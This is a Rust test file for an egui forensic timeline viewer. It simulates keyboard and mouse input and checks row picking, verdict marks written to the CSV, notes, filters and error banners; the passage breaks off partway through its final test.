//! The window, driven without a screen: the same frames a screen would be given, with
//! keys, clicks and typing put in as a person would, and the CSV read back afterwards.

use std::path::{Path, PathBuf};

use egui::{pos2, vec2, Key, Modifiers, Rect};

use super::*;
use crate::sheet::err::ErrorCode;
use crate::sheet::table::testing::{body, dir, header, read, row, write, R};

struct Win {
    ctx: egui::Context,
    app: App,
    time: f64,
    size: egui::Vec2,
    mods: Modifiers,
    mods_sent: Modifiers,
    events: Vec<egui::Event>,
    /// What the frames asked to be put on the clipboard.
    copied: Vec<String>,
    dropped: Vec<PathBuf>,
    /// Whether the window has the keyboard, as the windowing says it.
    focused: bool,
    /// When the last frame asked for the next one: `None` when it asked for none.
    repaint: Option<std::time::Duration>,
}

/// A file dropped on the window, as the windowing would hand it over.
#[derive(Debug)]
struct Dropped(PathBuf);

impl egui::DroppedFile for Dropped {
    fn path(&self) -> &Path {
        &self.0
    }

    fn bytes(&self) -> std::result::Result<Vec<u8>, String> {
        std::fs::read(&self.0).map_err(|e| e.to_string())
    }
}

impl Win {
    fn open(start: StartOptions) -> Win {
        Win::sized(start, vec2(1500.0, 940.0))
    }

    fn sized(start: StartOptions, size: egui::Vec2) -> Win {
        let ctx = egui::Context::default();
        let app = App::new(&ctx, "nothing".to_string(), start);
        let mut w = Win { ctx, app, time: 1.0, size, mods: Modifiers::default(), mods_sent: Modifiers::default(), events: Vec::new(), copied: Vec::new(), dropped: Vec::new(), focused: true, repaint: None };
        w.settle();
        w
    }

    /// A window on a timeline of `n` rows written for the test.
    fn on(tag: &str, n: usize) -> (Win, PathBuf) {
        let d = dir(&format!("win_{tag}"));
        let p = write(&d, "timeline.csv", &body(n, "\n"));
        (Win::open(StartOptions { timelines: vec![p.clone()], ..Default::default() }), p)
    }

    /// One frame, a twentieth of a second after the last.
    fn frame(&mut self) {
        let mut events = std::mem::take(&mut self.events);
        if self.mods != self.mods_sent {
            // the keys held are said before what is pressed with them
            events.insert(0, egui::Event::ModifiersChanged(self.mods));
            self.mods_sent = self.mods;
        }
        let mut input = egui::RawInput { screen_rect: Some(Rect::from_min_size(pos2(0.0, 0.0), self.size)), time: Some(self.time), events, focused: self.focused, ..Default::default() };
        input.viewports.entry(egui::ViewportId::ROOT).or_default().focused = Some(self.focused);
        input.dropped_files = std::mem::take(&mut self.dropped).into_iter().map(|p| std::sync::Arc::new(Dropped(p)) as egui::DroppedFileHandle).collect();
        self.time += 0.05;
        let app = &mut self.app;
        let mut out = self.ctx.run_ui(input, |ui| app.frame(ui));
        out.textures_delta.clear();
        // (egui says "never" with the longest time there is)
        self.repaint = out.viewport_output.get(&egui::ViewportId::ROOT).map(|v| v.repaint_delay).filter(|d| *d < std::time::Duration::from_secs(3600 * 24 * 365));
        for c in out.platform_output.commands {
            if let egui::OutputCommand::CopyText(text) = c {
                self.copied.push(text);
            }
        }
    }

    fn key(&mut self, key: Key) {
        for pressed in [true, false] {
            self.events.push(egui::Event::Key { key, physical_key: None, pressed, repeat: false, modifiers: self.mods });
            self.frame();
        }
    }

    /// A key with modifiers held, let go of afterwards.
    fn key_with(&mut self, key: Key, mods: Modifiers) {
        self.mods = mods;
        self.key(key);
        self.mods = Modifiers::default();
        self.frame();
    }

    /// A key that also types a character, as a keyboard sends both.
    fn typed_key(&mut self, key: Key, text: &str) {
        self.events.push(egui::Event::Key { key, physical_key: None, pressed: true, repeat: false, modifiers: self.mods });
        self.events.push(egui::Event::Text(text.to_string()));
        self.frame();
        self.events.push(egui::Event::Key { key, physical_key: None, pressed: false, repeat: false, modifiers: self.mods });
        self.frame();
    }

    fn text(&mut self, text: &str) {
        self.events.push(egui::Event::Text(text.to_string()));
        self.frame();
    }

    fn click(&mut self, at: egui::Pos2) {
        self.events.push(egui::Event::PointerMoved(at));
        self.frame();
        for pressed in [true, false] {
            self.events.push(egui::Event::PointerButton { pos: at, button: egui::PointerButton::Primary, pressed, modifiers: self.mods });
            self.frame();
        }
    }

    fn click_with(&mut self, at: egui::Pos2, mods: Modifiers) {
        self.mods = mods;
        self.click(at);
        self.mods = Modifiers::default();
        self.frame();
    }

    fn drag(&mut self, from: egui::Pos2, to: egui::Pos2) {
        self.events.push(egui::Event::PointerMoved(from));
        self.frame();
        self.events.push(egui::Event::PointerButton { pos: from, button: egui::PointerButton::Primary, pressed: true, modifiers: self.mods });
        self.frame();
        for k in 1..=6 {
            self.events.push(egui::Event::PointerMoved(from + (to - from) * (k as f32 / 6.0)));
            self.frame();
        }
        self.events.push(egui::Event::PointerButton { pos: to, button: egui::PointerButton::Primary, pressed: false, modifiers: self.mods });
        self.frame();
        self.frame();
    }

    /// Frames until something that other threads work on is so.
    fn until(&mut self, what: &str, so: impl Fn(&App) -> bool) {
        let end = std::time::Instant::now() + std::time::Duration::from_secs(60);
        loop {
            self.frame();
            if so(&self.app) {
                return;
            }
            assert!(std::time::Instant::now() < end, "never came: {}", what);
            std::thread::sleep(std::time::Duration::from_millis(2));
        }
    }

    fn settle(&mut self) {
        self.until("the rows shown", |a| a.settled());
    }

    fn written(&mut self) {
        self.until("the marks written", |a| a.pending() == 0);
    }

    /// Where on the screen the row at a place among the rows shown is.
    fn row_pos(&mut self, place: usize) -> egui::Pos2 {
        self.frame();
        let r = self.app.table_rect;
        pos2(r.left() + 60.0, r.top() + (place - self.app.scroll.first) as f32 * ROW_H + ROW_H * 0.5 - self.app.scroll.off)
    }

    fn click_row(&mut self, place: usize) {
        let at = self.row_pos(place);
        self.click(at);
    }

    fn focus(&mut self, id: egui::Id) {
        self.ctx.memory_mut(|m| m.request_focus(id));
        self.frame();
        self.frame();
        assert_eq!(self.ctx.memory(|m| m.focused()), Some(id), "the text box took the keyboard");
    }

    fn unfocus(&mut self) {
        if let Some(id) = self.ctx.memory(|m| m.focused()) {
            self.ctx.memory_mut(|m| m.surrender_focus(id));
        }
        self.frame();
        self.frame();
    }

    fn banner_codes(&self) -> Vec<ErrorCode> {
        self.app.banners.iter().filter_map(|b| b.code).collect()
    }

    /// The row in the detail, as its place in the file (the rows of `body` are in order).
    fn cursor(&self) -> Option<u32> {
        self.app.cursor
    }
}

fn note_box() -> egui::Id {
    egui::Id::unique("note_one")
}

/// The verdict and the note of every row of a timeline, as the file has them now.
fn marks_in(p: &Path) -> Vec<(String, String)> {
    let t = read(&[p.to_path_buf()]);
    (0..t.rows.len() as u32).map(|r| (t.mark(r).verdict, t.mark(r).notes)).collect()
}

fn verdicts_in(p: &Path) -> Vec<(usize, String)> {
    marks_in(p).into_iter().enumerate().filter(|(_, m)| !m.0.is_empty()).map(|(i, m)| (i, m.0)).collect()
}

fn ctrl() -> Modifiers {
    Modifiers { ctrl: true, command: !cfg!(target_os = "macos"), ..Default::default() }
}

fn cmd() -> Modifiers {
    Modifiers { mac_cmd: true, command: true, ..Default::default() }
}

// ------------------------------------------------------------------ opening

#[test]
fn a_timeline_opens_with_every_row_shown() {
    let (w, _) = Win::on("opens", 200);
    assert_eq!(w.app.t.rows.len(), 200);
    assert_eq!(w.app.shown_len(), 200);
    assert_eq!(w.app.view, View::Timeline);
    assert!(w.app.banners.is_empty() && !w.app.filtered());
    assert_eq!(w.app.t.flagged.len(), 40, "every tenth row twice is flagged");
    assert_eq!(w.app.density.bins.iter().map(|b| *b as u64).sum::<u64>() + w.app.density.before + w.app.density.after, 200);
}

#[test]
fn several_timelines_are_one_table_in_time_order() {
    let d = dir("win_two");
    let a = write(&d, "a.csv", &body(60, "\n"));
    let late = format!("{}\n{}\n", header(), row("2026-11-03T00:30:30Z", &R { computer: "WS02", path: "etc/late.svc", ..Default::default() }));
    let b = write(&d, "b.csv", &late);
    let w = Win::open(StartOptions { timelines: vec![a, b], ..Default::default() });
    assert_eq!(w.app.t.files.len(), 2);
    assert_eq!(w.app.shown_len(), 61);
    // the row of the second file lies between the rows of the first
    let place = (0..61).find(|p| w.app.t.name(&w.app.t.rows[w.app.row_at(*p) as usize]) == "etc/late.svc").unwrap();
    assert_eq!(place, 31);
}

#[test]
fn with_no_timeline_the_window_says_how_to_open_one() {
    let mut w = Win::open(StartOptions::default());
    assert!(w.app.t.files.is_empty());
    // no key does anything on it, and none panics
    for k in [Key::ArrowDown, Key::J, Key::Num1, Key::Enter, Key::Slash, Key::N, Key::A, Key::R, Key::U, Key::P, Key::F, Key::Escape] {
        w.key(k);
    }
    assert_eq!(w.cursor(), None);
    assert_eq!(w.app.view, View::Timeline);
    assert!(w.app.banners.is_empty());
}

#[test]
fn a_timeline_that_is_not_there_is_err_table_not_found_in_a_banner() {
    let d = dir("win_missing");
    let mut w = Win::open(StartOptions { timelines: vec![d.join("nothing.csv")], ..Default::default() });
    w.settle();
    assert_eq!(w.banner_codes(), vec![ErrorCode::TableNotFound]);
    assert!(w.app.banners[0].text.starts_with("ED730_TABLE_NOT_FOUND: "), "{}", w.app.banners[0].text);
    assert!(w.app.t.files.is_empty(), "the window stays on its empty state");
}

#[test]
fn a_file_that_is_no_timeline_is_refused_with_its_code_and_the_one_open_stays() {
    let (mut w, _) = Win::on("win_not_ours", 20);
    let d = dir("win_not_ours_other");
    // nineteen columns, and not etcdump's: the timeline of another tool
    let header: Vec<String> = (0..19).map(|i| format!("column{i}")).collect();
    let other = write(&d, "other.csv", &format!("{}\n{}\n", header.join(","), vec!["x"; 19].join(",")));
    w.app.do_action(Action::Open(vec![other]));
    w.settle();
    assert_eq!(w.banner_codes(), vec![ErrorCode::TableNotEtcdump]);
    // and one with fewer columns says that
    w.app.banners.clear();
    let two = write(&d, "two.csv", "name,value\nx,1\n");
    w.app.do_action(Action::Open(vec![two]));
    w.settle();
    assert_eq!(w.banner_codes(), vec![ErrorCode::TableColumnCount]);
    assert_eq!(w.app.t.rows.len(), 20, "the timeline that was open is still open");
}

#[test]
fn a_file_dropped_on_the_window_is_opened() {
    let (mut w, _) = Win::on("win_drop", 10);
    let d = dir("win_drop_other");
    let other = write(&d, "second.csv", &body(33, "\n"));
    w.dropped.push(other);
    w.frame();
    w.settle();
    assert_eq!(w.app.t.rows.len(), 33);
}

#[test]
fn more_rows_than_allowed_is_err_table_too_large() {
    let d = dir("win_too_large");
    let p = write(&d, "t.csv", &body(50, "\n"));
    let mut w = Win::open(StartOptions { timelines: vec![p], max_rows: Some(10), ..Default::default() });
    w.settle();
    assert_eq!(w.banner_codes(), vec![ErrorCode::TableTooLarge]);
}

// ------------------------------------------------------------------ keys

#[test]
fn arrows_and_j_k_move_the_row_picked() {
    let (mut w, _) = Win::on("keys_move", 200);
    w.key(Key::ArrowDown);
    assert_eq!(w.cursor(), Some(0), "the first key picks the first row");
    w.key(Key::ArrowDown);
    w.key(Key::J);
    assert_eq!(w.cursor(), Some(2));
    w.key(Key::K);
    assert_eq!(w.cursor(), Some(1));
    w.key(Key::ArrowUp);
    w.key(Key::ArrowUp);
    w.key(Key::ArrowUp);
    assert_eq!(w.cursor(), Some(0), "it stops at the first row");
    w.key(Key::End);
    assert_eq!(w.cursor(), Some(199));
    w.key(Key::J);
    assert_eq!(w.cursor(), Some(199), "and at the last");
    w.key(Key::Home);
    assert_eq!(w.cursor(), Some(0));
    w.key(Key::PageDown);
    let page = w.cursor().unwrap();
    assert!(page > 5 && page < 60, "a screen of rows, not one and not all: {page}");
    w.key(Key::PageUp);
    assert_eq!(w.cursor(), Some(0));
    assert_eq!(w.app.selected.len(), 1);
}

#[test]
fn the_row_picked_by_a_key_is_brought_into_sight() {
    let (mut w, _) = Win::on("keys_sight", 500);
    w.key(Key::End);
    w.frame();
    let rows = w.app.scroll.rows(500, w.app.table_rect.height());
    assert!(rows.contains(&499), "{rows:?} {:?} cursor {:?} to {:?}", w.app.scroll, w.app.cursor, w.app.scroll_to);
    w.key(Key::Home);
    w.frame();
    assert_eq!(w.app.scroll.first, 0);
}

#[test]
fn shift_and_an_arrow_pick_a_run_of_rows() {
    let (mut w, _) = Win::on("keys_shift", 100);
    w.click_row(4);
    for _ in 0..3 {
        w.key_with(Key::ArrowDown, Modifiers { shift: true, ..Default::default() });
    }
    assert_eq!(w.app.selected.iter().copied().collect::<Vec<_>>(), vec![4, 5, 6, 7]);
    assert_eq!(w.cursor(), Some(7));
    w.key_with(Key::ArrowUp, Modifiers { shift: true, ..Default::default() });
    assert_eq!(w.app.selected.iter().copied().collect::<Vec<_>>(), vec![4, 5, 6]);
    // a plain arrow lets go of the run
    w.key(Key::ArrowDown);
    assert_eq!(w.app.selected.iter().copied().collect::<Vec<_>>(), vec![7]);
}

#[test]
fn enter_and_space_open_and_close_the_detail() {
    let (mut w, _) = Win::on("keys_enter", 50);
    w.click_row(2);
    assert!(w.app.detail_open);
    w.key(Key::Enter);
    assert!(!w.app.detail_open);
    assert_eq!(w.cursor(), Some(2), "the row stays picked");
    w.key(Key::Space);
    assert!(w.app.detail_open);
}

#[test]
fn enter_with_no_row_picked_picks_the_first() {
    let (mut w, _) = Win::on("keys_enter_first", 50);
    w.key(Key::Enter);
    assert_eq!(w.cursor(), Some(0));
    assert!(w.app.detail_open);
}

#[test]
fn one_two_three_mark_the_row_and_the_csv_has_it_on_that_row() {
    let (mut w, p) = Win::on("keys_marks", 60);
    for (place, key, word) in [(7usize, Key::Num1, "confirmed"), (21, Key::Num2, "suspicious"), (40, Key::Num3, "benign")] {
        w.click_row(place % 20);
        // the row wanted is gone to with the keys, so that it is far from the click
        while w.cursor() != Some(place as u32) {
            w.key(Key::J);
        }
        w.key(key);
        w.written();
        assert_eq!(w.app.t.mark(place as u32).verdict, word);
    }
    assert_eq!(verdicts_in(&p), vec![(7, "confirmed".to_string()), (21, "suspicious".to_string()), (40, "benign".to_string())]);
    assert!(w.app.banners.is_empty());
}

#[test]
fn the_same_key_again_takes_the_verdict_off_and_zero_does_too() {
    let (mut w, p) = Win::on("keys_unmark", 30);
    w.click_row(3);
    w.key(Key::Num2);
    w.written();
    assert_eq!(verdicts_in(&p), vec![(3, "suspicious".to_string())]);
    w.key(Key::Num2);
    w.written();
    assert!(verdicts_in(&p).is_empty());
    w.key(Key::Num1);
    w.key(Key::Num3);
    w.written();
    assert_eq!(verdicts_in(&p), vec![(3, "benign".to_string())], "another verdict takes the place of the first");
    w.key(Key::Num0);
    w.written();
    assert!(verdicts_in(&p).is_empty());
}

#[test]
fn marks_made_one_right_after_another_are_all_written_and_none_is_called_lost() {
    // the write of the first is still under way, or just over, when the next is made
    let (mut w, p) = Win::on("keys_quick", 40);
    w.click_row(5);
    for round in 0..30 {
        for key in [Key::Num1, Key::Num0, Key::Num2, Key::Num3] {
            w.key(key);
        }
        assert!(w.app.banners.is_empty(), "round {round}: {:?}", w.app.banners.iter().map(|b| &b.text).collect::<Vec<_>>());
    }
    w.written();
    assert!(w.app.banners.is_empty() && w.app.unsaved() == 0);
    assert_eq!(verdicts_in(&p), vec![(5, "benign".to_string())]);
}

#[test]
fn a_verdict_key_with_no_row_picked_marks_nothing() {
    let (mut w, p) = Win::on("keys_none", 30);
    w.key(Key::Num1);
    w.written();
    assert!(verdicts_in(&p).is_empty());
    assert_eq!(w.app.t.marked(), 0);
}

#[test]
fn no_key_is_taken_with_ctrl_cmd_or_alt_held() {
    let (mut w, p) = Win::on("keys_mods", 60);
    w.click_row(5);
    for mods in [ctrl(), cmd(), Modifiers { alt: true, ..Default::default() }, Modifiers { ctrl: true, shift: true, command: !cfg!(target_os = "macos"), ..Default::default() }] {
        for key in [Key::Num1, Key::Num2, Key::Num3, Key::Num0, Key::J, Key::K, Key::ArrowDown, Key::ArrowUp, Key::End, Key::Enter, Key::Space, Key::N, Key::A, Key::R, Key::U, Key::P, Key::F, Key::T, Key::Slash, Key::Questionmark, Key::Escape] {
            w.key_with(key, mods);
        }
        assert_eq!(w.cursor(), Some(5), "{mods:?}");
        assert_eq!(w.app.view, View::Timeline, "{mods:?}");
        assert!(w.app.detail_open && w.app.dialog.is_none(), "{mods:?}");
        assert_eq!(w.ctx.memory(|m| m.focused()), None, "{mods:?}: the filter did not take the keyboard");
    }
    w.written();
    assert!(verdicts_in(&p).is_empty(), "Ctrl+1 is not a verdict");
    assert_eq!(w.app.t.marked(), 0);
}

#[test]
fn no_key_is_taken_while_the_filter_is_typed_in() {
    let (mut w, p) = Win::on("keys_typing", 60);
    w.click_row(5);
    w.focus(w.app.search_id);
    for (key, ch) in [(Key::Num1, "1"), (Key::J, "j"), (Key::Num2, "2"), (Key::K, "k"), (Key::N, "n"), (Key::A, "a"), (Key::R, "r"), (Key::U, "u"), (Key::P, "p"), (Key::F, "f"), (Key::Num0, "0"), (Key::Num3, "3")] {
        w.typed_key(key, ch);
    }
    w.typed_key(Key::Space, " ");
    assert_eq!(w.app.expr, "1j2knarupf03 ", "the keys are text, in the box");
    assert_eq!(w.cursor(), Some(5), "and the row did not move");
    assert_eq!(w.app.view, View::Timeline);
    w.written();
    assert!(verdicts_in(&p).is_empty(), "nor was it marked");
}

#[test]
fn no_key_is_taken_while_a_note_is_typed() {
    let (mut w, p) = Win::on("keys_note", 60);
    w.click_row(5);
    w.focus(note_box());
    for (key, ch) in [(Key::Num1, "1"), (Key::J, "j"), (Key::Num3, "3"), (Key::T, "t")] {
        w.typed_key(key, ch);
    }
    assert_eq!(w.app.note, "1j3t");
    assert_eq!(w.cursor(), Some(5));
    w.unfocus();
    w.written();
    assert_eq!(marks_in(&p)[5], (String::new(), "1j3t".to_string()), "a note, and no verdict");
}

#[test]
fn slash_gives_the_keyboard_to_the_filter_without_typing_itself() {
    let (mut w, _) = Win::on("keys_slash", 60);
    w.typed_key(Key::Slash, "/");
    w.frame();
    assert_eq!(w.ctx.memory(|m| m.focused()), Some(w.app.search_id));
    assert_eq!(w.app.expr, "", "the slash is not in the box");
    w.text("run");
    w.settle();
    assert_eq!(w.app.expr, "run");
    assert_eq!(w.app.shown_len(), 20, "one row in three is a .run key");
}

#[test]
fn escape_closes_a_dialog_before_anything_else() {
    let (mut w, _) = Win::on("keys_esc", 60);
    w.click_row(3);
    w.click_with(pos2(0.0, 0.0), Modifiers::default());
    w.key(Key::Questionmark);
    assert!(matches!(w.app.dialog, Some(dialogs::Dialog::Keys)));
    // with a dialog open the keys of the table are not taken
    w.key(Key::J);
    w.key(Key::Num1);
    assert_eq!(w.cursor(), Some(3));
    assert_eq!(w.app.t.marked(), 0);
    w.key(Key::Escape);
    assert!(w.app.dialog.is_none(), "the first Esc closes the dialog");
    assert_eq!(w.cursor(), Some(3), "and nothing else");
    w.key(Key::Escape);
    assert_eq!(w.cursor(), None, "the second lets go of the row");
}

#[test]
fn escape_lets_go_of_a_run_of_rows_before_the_row() {
    let (mut w, _) = Win::on("keys_esc_run", 60);
    w.click_row(3);
    let at = w.row_pos(6);
    w.click_with(at, Modifiers { shift: true, ..Default::default() });
    assert_eq!(w.app.selected.len(), 4);
    w.key(Key::Escape);
    assert_eq!(w.app.selected.iter().copied().collect::<Vec<_>>(), vec![6]);
    assert_eq!(w.cursor(), Some(6));
}

#[test]
fn f_goes_to_the_next_row_a_hunt_flagged() {
    let (mut w, _) = Win::on("keys_f", 60);
    w.key(Key::F);
    assert_eq!(w.cursor(), Some(3));
    w.key(Key::F);
    assert_eq!(w.cursor(), Some(7));
    w.key(Key::F);
    assert_eq!(w.cursor(), Some(13));
    w.key_with(Key::F, Modifiers { shift: true, ..Default::default() });
    assert_eq!(w.cursor(), Some(7));
    w.key(Key::End);
    w.key(Key::F);
    assert_eq!(w.cursor(), Some(59), "after the last one it stays, and says so");
    assert!(w.app.toast.as_ref().is_some_and(|t| t.0.contains("No flagged row")));
}

#[test]
fn n_gives_the_keyboard_to_the_note_of_the_row_picked_without_typing_itself() {
    let (mut w, p) = Win::on("keys_n", 30);
    // with no row picked there is no note to type: it says so
    w.typed_key(Key::N, "n");
    assert!(w.app.toast.as_ref().is_some_and(|t| t.0.contains("Pick a row first")));
    assert_eq!(w.ctx.memory(|m| m.focused()), None);
    w.click_row(4);
    w.key(Key::Enter);
    assert!(!w.app.detail_open, "the detail was closed");
    w.typed_key(Key::N, "n");
    w.frame();
    assert!(w.app.detail_open, "N opens the detail it types in");
    assert_eq!(w.ctx.memory(|m| m.focused()), Some(note_box()));
    assert_eq!(w.app.note, "", "the n is not in the note");
    w.text("opened right before the upload");
    // keys typed in the note are letters of it, not keys of the window
    w.typed_key(Key::Num1, "1");
    w.typed_key(Key::P, "p");
    assert_eq!((w.app.view, w.app.t.mark(4).verdict.as_str()), (View::Timeline, ""));
    w.unfocus();
    w.written();
    assert_eq!(marks_in(&p)[4], (String::new(), "opened right before the upload1p".to_string()));
    assert_eq!(marks_in(&p).iter().filter(|m| !m.1.is_empty()).count(), 1, "and on no other row");
}

#[test]
fn t_a_r_u_p_change_the_view() {
    let (mut w, _) = Win::on("keys_views", 60);
    for (key, view) in [(Key::P, View::Files), (Key::A, View::Areas), (Key::R, View::Rules), (Key::U, View::Users), (Key::T, View::Timeline)] {
        w.key(key);
        w.settle();
        assert_eq!(w.app.view, view);
    }
}

// ------------------------------------------------------------------ clicks

#[test]
fn a_click_picks_a_row_and_its_detail_stays_until_another_is_picked() {
    let (mut w, _) = Win::on("click_detail", 200);
    w.click_row(9);
    assert_eq!(w.cursor(), Some(9));
    // a filter that leaves the row out: the detail is still of that row
    w.app.expr = "key0100".to_string();
    w.app.refilter();
    w.settle();
    assert_eq!(w.app.shown_len(), 1);
    assert_eq!(w.cursor(), Some(9), "the detail did not jump to another row");
    assert!(w.app.selected.is_empty(), "but a key would no longer mark a row out of sight");
    assert_eq!(w.app.place_of(9), None);
    w.click_row(0);
    assert_eq!(w.cursor(), Some(100));
}

#[test]
fn shift_click_picks_up_to_the_row_and_ctrl_click_adds_one() {
    let (mut w, _) = Win::on("click_many", 100);
    w.click_row(2);
    let at = w.row_pos(6);
    w.click_with(at, Modifiers { shift: true, ..Default::default() });
    assert_eq!(w.app.selected.iter().copied().collect::<Vec<_>>(), vec![2, 3, 4, 5, 6]);
    let at = w.row_pos(10);
    w.click_with(at, ctrl());
    assert_eq!(w.app.selected.len(), 6);
    assert!(w.app.selected.contains(&10));
    let at = w.row_pos(4);
    w.click_with(at, ctrl());
    assert!(!w.app.selected.contains(&4), "a second Ctrl+click lets go of the row");
    assert_eq!(w.app.selected.len(), 5);
}

#[test]
fn a_click_on_the_time_header_turns_the_order() {
    let (mut w, _) = Win::on("click_order", 50);
    assert_eq!(w.app.row_at(0), 0);
    let r = w.app.table_rect;
    w.click(pos2(r.left() + 40.0, r.top() - 14.0));
    assert!(w.app.newest_first);
    assert_eq!(w.app.row_at(0), 49);
    assert_eq!(w.app.place_of(49), Some(0));
    w.key(Key::ArrowDown);
    assert_eq!(w.cursor(), Some(49), "down is still the row below on the screen");
    w.key(Key::ArrowDown);
    assert_eq!(w.cursor(), Some(48));
}

#[test]
fn a_drag_over_the_strip_sets_the_time_range() {
    let (mut w, _) = Win::on("strip_drag", 600);
    w.frame();
    let s = w.app.strip_rect;
    assert!(s.width() > 400.0, "{s:?}");
    w.drag(pos2(s.left() + s.width() * 0.25, s.center().y), pos2(s.left() + s.width() * 0.5, s.center().y));
    let (from, to) = (w.app.from.expect("a start"), w.app.to.expect("an end"));
    assert!(from < to);
    let shown = w.app.shown_len();
    assert!((120..=180).contains(&shown), "a quarter of the 600 rows, give or take a bar: {shown}");
    assert!(!w.app.from_text.is_empty() && !w.app.to_text.is_empty(), "the boxes say the range");
    // a double click takes it off
    let at = pos2(s.center().x, s.center().y);
    w.click(at);
    w.click(at);
    assert_eq!((w.app.from, w.app.to), (None, None));
    assert_eq!(w.app.shown_len(), 600);
}

// ------------------------------------------------------------------ filters

#[test]
fn the_filter_typed_is_asked_for_once_the_typing_stops() {
    let (mut w, _) = Win::on("filter_typed", 300);
    w.focus(w.app.search_id);
    w.text(".ru");
    assert_eq!(w.app.shown_len(), 300, "not at every key");
    w.text("n");
    w.settle();
    assert_eq!(w.app.shown_len(), 100);
    assert!(w.app.filtered());
}

#[test]
fn a_filter_that_cannot_be_read_says_why_and_leaves_the_rows() {
    let (mut w, _) = Win::on("filter_bad", 100);
    for (text, code) in [("nocolumn:x", ErrorCode::FilterUnknownColumn), ("path:\"unclosed", ErrorCode::FilterUnterminatedQuote), ("size>big", ErrorCode::FilterBadNumber), ("state=odd", ErrorCode::FilterBadState), ("hunt=odd", ErrorCode::FilterBadHunt), ("verdict=maybe", ErrorCode::FilterBadVerdict), ("timestamp=2026", ErrorCode::FilterTimeColumn), ("user=", ErrorCode::FilterEmptyValue)] {
        w.app.expr = text.to_string();
        w.app.refilter();
        w.settle();
        assert_eq!(w.app.expr_error.as_ref().map(|e| e.code()), Some(code), "{text}");
        assert_eq!(w.app.shown_len(), 100, "{text}: the rows are as they were");
    }
    w.app.expr = "svc".to_string();
    w.app.refilter();
    w.settle();
    assert!(w.app.expr_error.is_none());
    assert_eq!(w.app.shown_len(), 66);
}

#[test]
fn a_time_that_cannot_be_read_says_why() {
    let (mut w, _) = Win::on("filter_time", 100);
    w.app.from_text = "yesterday".to_string();
    w.app.read_times();
    assert_eq!(w.app.time_error.as_ref().map(|e| e.code()), Some(ErrorCode::FilterBadTime));
    w.app.from_text = "2026-11-03 01:00".to_string();
    w.app.to_text = "2026-11-03 00:10".to_string();
    w.app.read_times();
    assert_eq!(w.app.time_error.as_ref().map(|e| e.code()), Some(ErrorCode::FilterTimeOrder));
    assert_eq!((w.app.from, w.app.to), (None, None), "a range that cannot be is not set");
    w.app.to_text = "2026-11-03 01:09".to_string();
    w.app.read_times();
    w.app.set_range();
    assert!(w.app.time_error.is_none());
    assert_eq!(w.app.shown_len(), 10);
}

#[test]
fn the_fast_filters_narrow_the_rows() {
    let (mut w, _) = Win::on("filter_quick", 200);
    w.app.quick.computers.insert("SRV01".to_string());
    w.app.refilter();
    w.settle();
    assert_eq!(w.app.shown_len(), 100);
    w.app.quick.hunt = "flagged".to_string();
    w.app.refilter();
    w.settle();
    assert_eq!(w.app.shown_len(), 40, "the flagged rows are all of SRV01");
    w.app.quick.hunt = "significant".to_string();
    w.app.refilter();
    w.settle();
    assert_eq!(w.app.shown_len(), 20);
    w.app.quick = Default::default();
    w.app.quick.states.insert("deleted".to_string());
    w.app.refilter();
    w.settle();
    assert_eq!(w.app.shown_len(), 50, "one row in four comes from a deleted cell");
    w.app.quick.states.insert("live".to_string());
    w.app.refilter();
    w.settle();
    assert_eq!(w.app.shown_len(), 175, "either state: the rest was read from a snapshot");
    w.app.quick = Default::default();
    w.app.quick.users.insert("alice".to_string());
    w.app.quick.areas.insert("systemd".to_string());
    w.app.refilter();
    w.settle();
    assert_eq!(w.app.shown_len(), (0..200).filter(|i| i % 3 == 0 && matches!(i % 5, 0 | 3)).count());
    w.app.quick = Default::default();
    w.app.quick.types.insert("cron_job".to_string());
    w.app.refilter();
    w.settle();
    assert_eq!(w.app.shown_len(), 40, "one row in five is of bytes");
    // the status line says the same rows on the command line
    assert_eq!(w.app.filter().args(), vec!["--ui-filter".to_string(), "item_type=cron_job".to_string()]);
}

#[test]
fn the_verdict_filter_follows_the_marks_made_in_the_window() {
    let (mut w, _) = Win::on("filter_verdict", 100);
    w.click_row(4);
    w.key(Key::Num1);
    w.click_row(8);
    w.key(Key::Num3);
    w.written();
    w.app.quick.verdict = "marked".to_string();
    w.app.refilter();
    w.settle();
    assert_eq!(w.app.shown_len(), 2);
    w.app.quick.verdict = "confirmed".to_string();
    w.app.refilter();
    w.settle();
    assert_eq!((w.app.shown_len(), w.app.row_at(0)), (1, 4));
    w.app.quick.verdict = "none".to_string();
    w.app.refilter();
    w.settle();
    assert_eq!(w.app.shown_len(), 98);
}

#[test]
fn the_time_range_trims_the_rows_at_once_and_lets_go_of_rows_out_of_it() {
    let (mut w, _) = Win::on("filter_range", 300);
    w.click_row(2);
    let t0 = w.app.t.rows[0].secs;
    w.app.do_action(Action::Range(Some(t0 + 600), Some(t0 + 1199)));
    assert_eq!(w.app.shown_len(), 10, "no thread is waited for");
    assert!(w.app.selected.is_empty());
    assert_eq!(w.cursor(), Some(2));
    w.key(Key::Num1);
    w.written();
    assert_eq!(w.app.t.marked(), 0, "a key does not mark a row that is not shown");
    w.app.do_action(Action::Range(None, None));
    assert_eq!(w.app.shown_len(), 300);
}

#[test]
fn rows_named_by_agentc00pr_are_the_only_ones_shown() {
    let d = dir("win_events");
    let p = write(&d, "t.csv", &body(100, "\n"));
    let events = crate::sheet::agentlink::named(&["2026-11-03 00:07:00,etc/vendor/suite/conf.d/key0007.svc,ExecStart,SRV01,etc:ssh,target_id=1007; machine=ws01".to_string(), "2026-11-03 00:20:00,,,,,".to_string()], None).unwrap();
    let w = Win::open(StartOptions { timelines: vec![p], events, ..Default::default() });
    assert_eq!(w.app.shown_len(), 2);
    assert_eq!((w.app.row_at(0), w.app.row_at(1)), (7, 20));
    assert!(w.app.banners.is_empty());
}

#[test]
fn rows_named_that_are_not_in_the_timeline_are_err_agent_no_rows() {
    let d = dir("win_events_none");
    let p = write(&d, "t.csv", &body(100, "\n"));
    let events = crate::sheet::agentlink::named(&["2031-01-01 00:00:00,,,,,elsewhere".to_string()], None).unwrap();
    let w = Win::open(StartOptions { timelines: vec![p], events, ..Default::default() });
    assert_eq!(w.app.shown_len(), 0);
    assert_eq!(w.banner_codes(), vec![ErrorCode::AgentNoRows]);
    assert!(w.app.banners[0].text.starts_with("ED810_AGENT_NO_ROWS: "), "{}", w.app.banners[0].text);
}

#[test]
fn ui_row_opens_on_that_row_and_one_beyond_the_rows_is_err_window_row_not_found() {
    let d = dir("win_row");
    let p = write(&d, "t.csv", &body(100, "\n"));
    let w = Win::open(StartOptions { timelines: vec![p.clone()], filters: vec!["hunt=flagged".to_string()], row: Some(2), ..Default::default() });
    assert_eq!(w.cursor(), Some(7), "the second of the flagged rows");
    assert!(w.app.banners.is_empty());
